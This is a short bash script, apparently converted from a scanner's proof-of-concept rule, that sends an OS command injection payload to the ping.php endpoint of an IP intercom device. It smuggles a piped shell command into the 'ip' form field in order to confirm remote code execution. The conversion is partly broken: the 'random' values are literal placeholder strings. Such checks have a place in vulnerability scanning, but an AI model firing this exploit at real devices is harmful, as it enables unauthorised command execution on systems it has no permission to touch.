#!/bin/bash
# Converted from pocs\spon-ip-intercom-ping-rce.yml

r1="randomLowercase(10)"
r2="randomLowercase(10)"
r3="randomLowercase(10)"
r4="randomLowercase(10)"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/php/ping.php" "Content-Type:application/x-www-form-urlencoded; charset=UTF-8" "jsondata[ip]=%7C echo $r1${$r2}$r3^$r4&jsondata[type]=0
"
